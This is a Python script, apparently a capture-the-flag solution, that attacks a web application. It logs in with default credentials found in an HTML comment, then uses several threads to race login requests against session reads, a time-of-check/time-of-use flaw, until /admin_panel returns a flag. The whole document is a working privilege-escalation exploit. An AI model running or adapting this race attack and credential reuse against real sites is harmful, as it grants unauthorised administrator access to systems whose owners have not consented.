import re, sys, threading, time, urllib.request, urllib.parse
base = sys.argv[1].rstrip('/')

class NoRedir(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *a, **k):
        return None
op = urllib.request.build_opener(NoRedir)

def req(path, data=None, cookie=None):
    r = urllib.request.Request(base + path, data=urllib.parse.urlencode(data).encode() if data else None)
    if cookie:
        r.add_header("Cookie", "session=" + cookie)
    try:
        resp = op.open(r, timeout=30)
    except urllib.error.HTTPError as e:
        resp = e
    return resp, resp.read().decode(errors="replace")

# default creds from the HTML comment: test:test
resp, _ = req("/login", {"username": "test", "password": "test"})
sid = re.search(r"session=([^;]+)", " ".join(resp.headers.get_all("Set-Cookie") or [])).group(1)
found = []
stop = time.time() + 180

def flipper():
    # TOCTOU: admin_panel verifies the session it loaded, then re-reads it from the DB;
    # a failed admin login on the same session rewrites username=admin in between
    while not found and time.time() < stop:
        req("/login", {"username": "admin", "password": "x"}, sid)
        req("/login", {"username": "test", "password": "test"}, sid)

def checker():
    while not found and time.time() < stop:
        _, txt = req("/admin_panel", cookie=sid)
        m = re.search(r"FLAG\{[0-9a-f]+\}", txt)
        if m:
            found.append(m.group(0))

ts = [threading.Thread(target=flipper) for _ in range(3)] + [threading.Thread(target=checker) for _ in range(6)]
for t in ts: t.start()
for t in ts: t.join()
print(found[0] if found else "not found")
sys.exit(0 if found else 1)
